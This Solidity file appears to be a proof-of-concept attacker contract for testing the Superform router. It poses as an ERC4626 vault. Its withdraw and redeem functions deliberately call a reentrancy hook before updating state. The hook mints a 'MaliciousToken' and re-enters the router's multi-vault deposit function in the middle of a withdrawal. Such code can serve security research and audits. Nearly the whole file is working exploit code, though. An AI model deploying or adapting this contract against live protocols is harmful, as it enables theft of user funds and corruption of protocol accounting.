// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/console.sol";
import "./MaliciousToken.sol";
import "./Interfaces.sol";
import "./SharedAccounting.sol";

/**
 * @title ERC4626CompliantVault
 * @notice ERC4626-compliant vault with shared accounting and reentrancy hooks
 */
contract ERC4626CompliantVault {
    // ERC4626 state
    address public immutable assetToken;
    SharedAccounting public immutable accounting;
    
    // ERC20 metadata
    string public name;
    string public symbol;
    uint8 public constant decimals = 18;
    
    // Reentrancy state
    address public router;
    address public superPositions;
    address public owner;
    address public factory;
    uint256 public superformId;
    uint256[] public allSuperformIds;
    
    // ERC20 allowance mapping
    mapping(address => mapping(address => uint256)) public allowance;
    
    // Events
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
    event Deposit(address indexed sender, address indexed owner, uint256 assets, uint256 shares);
    event Withdraw(address indexed sender, address indexed receiver, address indexed owner, uint256 assets, uint256 shares);
    
    constructor(address _asset, SharedAccounting _accounting, string memory _name, string memory _symbol) {
        assetToken = _asset;
        accounting = _accounting;
        name = _name;
        symbol = _symbol;
        owner = msg.sender;
    }
    
    function setRouter(address _router, address _superPositions, uint256 _superformId) external {
        require(msg.sender == owner, "Not owner");
        router = _router;
        superPositions = _superPositions;
        superformId = _superformId;
    }
    
    function setFactory(address _factory) external {
        require(msg.sender == owner, "Not owner");
        factory = _factory;
    }
    
    function setAllSuperformIds(uint256[] memory _ids) external {
        require(msg.sender == owner, "Not owner");
        allSuperformIds = _ids;
    }
    
    function approveRouter(address _router) external {
        require(msg.sender == owner, "Not owner");
        ISuperPositions(superPositions).setApprovalForAll(_router, true);
    }
    
    function callWithdrawal(SingleDirectMultiVaultStateReq memory req) external {
        require(msg.sender == owner, "Not owner");
        IRouter(router).singleDirectMultiVaultWithdraw(req);
    }
    
    // ERC4626 Required Functions
    
    function asset() external view returns (address) {
        return assetToken;
    }
    
    function totalAssets() external view returns (uint256) {
        return accounting.totalAssets();
    }
    
    function totalSupply() external view returns (uint256) {
        return accounting.totalSupply();
    }
    
    function balanceOf(address account) external view returns (uint256) {
        return accounting.balanceOf(account);
    }
    
    function convertToShares(uint256 assets) public view returns (uint256) {
        uint256 supply = accounting.totalSupply();
        uint256 assets_ = accounting.totalAssets();
        if (supply == 0 || assets_ == 0) {
            return assets; // 1:1 for new vault
        }
        return (assets * supply) / assets_;
    }
    
    function convertToAssets(uint256 shares) public view returns (uint256) {
        uint256 supply = accounting.totalSupply();
        uint256 assets_ = accounting.totalAssets();
        if (supply == 0) {
            return 0;
        }
        return (shares * assets_) / supply;
    }
    
    function maxDeposit(address) external pure returns (uint256) {
        return type(uint256).max;
    }
    
    function maxMint(address) external pure returns (uint256) {
        return type(uint256).max;
    }
    
    function maxWithdraw(address owner) external view returns (uint256) {
        return convertToAssets(accounting.balanceOf(owner));
    }
    
    function maxRedeem(address owner) external view returns (uint256) {
        return accounting.balanceOf(owner);
    }
    
    function previewDeposit(uint256 assets) external view returns (uint256) {
        return convertToShares(assets);
    }
    
    function previewMint(uint256 shares) external view returns (uint256) {
        return convertToAssets(shares);
    }
    
    function previewWithdraw(uint256 assets) external view returns (uint256) {
        return convertToShares(assets);
    }
    
    function previewRedeem(uint256 shares) external view returns (uint256) {
        return convertToAssets(shares);
    }
    
    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        // Transfer assets from caller
        require(IERC20(assetToken).transferFrom(msg.sender, address(this), assets), "Transfer failed");
        
        // Calculate shares
        uint256 supply = accounting.totalSupply();
        uint256 assets_ = accounting.totalAssets();
        if (supply == 0 || assets_ == 0) {
            shares = assets; // 1:1 for new vault
        } else {
            shares = (assets * supply) / assets_;
            require(shares > 0, "Zero shares");
        }
        
        // Update accounting
        accounting.addAssets(assets);
        accounting.addSupply(shares);
        accounting.addBalance(receiver, shares);
        
        emit Deposit(msg.sender, receiver, assets, shares);
        emit Transfer(address(0), receiver, shares);
        
        return shares;
    }
    
    function mint(uint256 shares, address receiver) external returns (uint256 assets) {
        // Calculate assets needed
        uint256 supply = accounting.totalSupply();
        uint256 assets_ = accounting.totalAssets();
        if (supply == 0 || assets_ == 0) {
            assets = shares; // 1:1 for new vault
        } else {
            assets = (shares * assets_) / supply;
            require(assets > 0, "Zero assets");
        }
        
        // Transfer assets from caller
        require(IERC20(assetToken).transferFrom(msg.sender, address(this), assets), "Transfer failed");
        
        // Update accounting
        accounting.addAssets(assets);
        accounting.addSupply(shares);
        accounting.addBalance(receiver, shares);
        
        emit Deposit(msg.sender, receiver, assets, shares);
        emit Transfer(address(0), receiver, shares);
        
        return assets;
    }
    
    function withdraw(uint256 assets, address receiver, address owner) external returns (uint256 shares) {
        // Calculate shares to burn
        shares = convertToShares(assets);
        require(shares > 0, "Zero shares");
        
        // Check authorization
        if (owner != msg.sender) {
            require(allowance[owner][msg.sender] >= shares, "Insufficient allowance");
            allowance[owner][msg.sender] -= shares;
        }
        
        // Check balance
        require(accounting.balanceOf(owner) >= shares, "Insufficient balance");
        
        // Trigger reentrancy hook before updating state
        _triggerReentrancyHook();
        
        // Update accounting
        accounting.removeBalance(owner, shares);
        accounting.removeSupply(shares);
        accounting.removeAssets(assets);
        
        // Transfer assets
        require(IERC20(assetToken).transfer(receiver, assets), "Transfer failed");
        
        emit Withdraw(msg.sender, receiver, owner, assets, shares);
        emit Transfer(owner, address(0), shares);
        
        return shares;
    }
    
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256 assets) {
        // Calculate assets to return
        assets = convertToAssets(shares);
        require(assets > 0, "Zero assets");
        
        // Check authorization
        if (owner != msg.sender) {
            require(allowance[owner][msg.sender] >= shares, "Insufficient allowance");
            allowance[owner][msg.sender] -= shares;
        }
        
        // Check balance
        require(accounting.balanceOf(owner) >= shares, "Insufficient balance");
        
        // Trigger reentrancy hook before updating state
        _triggerReentrancyHook();
        
        // Update accounting
        accounting.removeBalance(owner, shares);
        accounting.removeSupply(shares);
        accounting.removeAssets(assets);
        
        // Transfer assets
        require(IERC20(assetToken).transfer(receiver, assets), "Transfer failed");
        
        emit Withdraw(msg.sender, receiver, owner, assets, shares);
        emit Transfer(owner, address(0), shares);
        
        return assets;
    }
    
    // ERC20 Functions
    
    function transfer(address to, uint256 amount) external returns (bool) {
        require(accounting.balanceOf(msg.sender) >= amount, "Insufficient balance");
        accounting.transferBalance(msg.sender, to, amount);
        emit Transfer(msg.sender, to, amount);
        return true;
    }
    
    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(accounting.balanceOf(from) >= amount, "Insufficient balance");
        require(allowance[from][msg.sender] >= amount, "Insufficient allowance");
        
        allowance[from][msg.sender] -= amount;
        accounting.transferBalance(from, to, amount);
        
        emit Transfer(from, to, amount);
        return true;
    }
    
    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }
    
    // ERC1155 Receiver
    
    function supportsInterface(bytes4 interfaceId) external pure returns (bool) {
        return interfaceId == 0x4e2312e0 || interfaceId == 0x01ffc9a7;
    }
    
    function onERC1155Received(
        address,
        address,
        uint256,
        uint256,
        bytes calldata
    ) external pure returns (bytes4) {
        return 0xf23a6e61;
    }
    
    function onERC1155BatchReceived(
        address,
        address,
        uint256[] calldata,
        uint256[] calldata,
        bytes calldata
    ) external pure returns (bytes4) {
        return 0xbc197c81;
    }
    
    // Internal reentrancy hook
    
    function _triggerReentrancyHook() internal {
        if (router != address(0) && accounting.totalAssets() > 0) {
            console.log("=== TRIGGERING DEPOSITS DURING WITHDRAWAL/REDEEM ===");
            
            uint256[] memory idsToUse = allSuperformIds;
            if (idsToUse.length == 0 && factory != address(0)) {
                try ISuperformFactory(factory).getSuperformCount() returns (uint256 count) {
                    uint256 maxCheck = count < 50 ? count : 50;
                    idsToUse = new uint256[](maxCheck);
                    for (uint256 i = 0; i < maxCheck; i++) {
                        try ISuperformFactory(factory).superforms(i) returns (uint256 id) {
                            idsToUse[i] = id;
                        } catch {
                            break;
                        }
                    }
                } catch {}
            }
            
            if (idsToUse.length == 0) {
                idsToUse = new uint256[](1);
                idsToUse[0] = superformId;
            }
            
            address USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
            address WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
            address STETH_TOKEN = 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;
            
            for (uint256 i = 0; i < idsToUse.length; i++) {
                uint256 currentId = idsToUse[i];
                if (currentId == 0) continue;
                
                (address superformAddr,,) = ISuperformFactory(factory).getSuperform(currentId);
                address assetToken = address(0);
                
                try IBaseForm(superformAddr).asset() returns (address a) {
                    assetToken = a;
                } catch {
                    continue;
                }
                
                if (assetToken == address(0)) continue;
                
                uint256 vaultTokenBalance = IERC20(assetToken).balanceOf(address(this));
                
                uint256 minDepositAmount = 1;
                if (assetToken == USDC) {
                    minDepositAmount = 1e6;
                } else if (assetToken == WETH || assetToken == address(0)) {
                    minDepositAmount = 1;
                } else if (assetToken == STETH_TOKEN) {
                    minDepositAmount = 0.001 ether;
                }
                
                uint256 depositAmount = vaultTokenBalance >= minDepositAmount ? minDepositAmount : vaultTokenBalance;
                if (depositAmount < minDepositAmount) {
                    if (assetToken == assetToken && vaultTokenBalance < minDepositAmount) {
                        MaliciousToken(assetToken).mint(address(this), minDepositAmount);
                        vaultTokenBalance = IERC20(assetToken).balanceOf(address(this));
                        depositAmount = vaultTokenBalance;
                    } else if (vaultTokenBalance < minDepositAmount) {
                        continue;
                    }
                }
                
                IERC20(assetToken).approve(router, depositAmount);
                
                uint256[] memory superformIds = new uint256[](1);
                uint256[] memory amounts = new uint256[](1);
                uint256[] memory outputAmounts = new uint256[](1);
                uint256[] memory maxSlippages = new uint256[](1);
                bool[] memory hasDstSwaps = new bool[](1);
                bool[] memory retain4626s = new bool[](1);
                
                superformIds[0] = currentId;
                amounts[0] = depositAmount;
                outputAmounts[0] = depositAmount;
                maxSlippages[0] = 10000;
                hasDstSwaps[0] = false;
                retain4626s[0] = false;
                
                LiqRequest memory liqRequest = LiqRequest({
                    txData: new bytes(0),
                    token: assetToken,
                    interimToken: address(0),
                    bridgeId: 0,
                    liqDstChainId: 0,
                    nativeAmount: 0
                });
                
                LiqRequest[] memory liqRequests = new LiqRequest[](1);
                liqRequests[0] = liqRequest;
                
                MultiVaultSFData memory superformData = MultiVaultSFData({
                    superformIds: superformIds,
                    amounts: amounts,
                    outputAmounts: outputAmounts,
                    maxSlippages: maxSlippages,
                    liqRequests: liqRequests,
                    permit2data: new bytes(0),
                    hasDstSwaps: hasDstSwaps,
                    retain4626s: retain4626s,
                    receiverAddress: owner,
                    receiverAddressSP: address(this), // Vault receives SuperPositions during reentrancy
                    extraFormData: new bytes(0)
                });
                
                SingleDirectMultiVaultStateReq memory depositReq = SingleDirectMultiVaultStateReq({
                    superformData: superformData
                });
                
                try IRouter(router).singleDirectMultiVaultDeposit(depositReq) {
                    // Success
                } catch {
                    // Continue to next superform
                }
            }
        }
    }
}



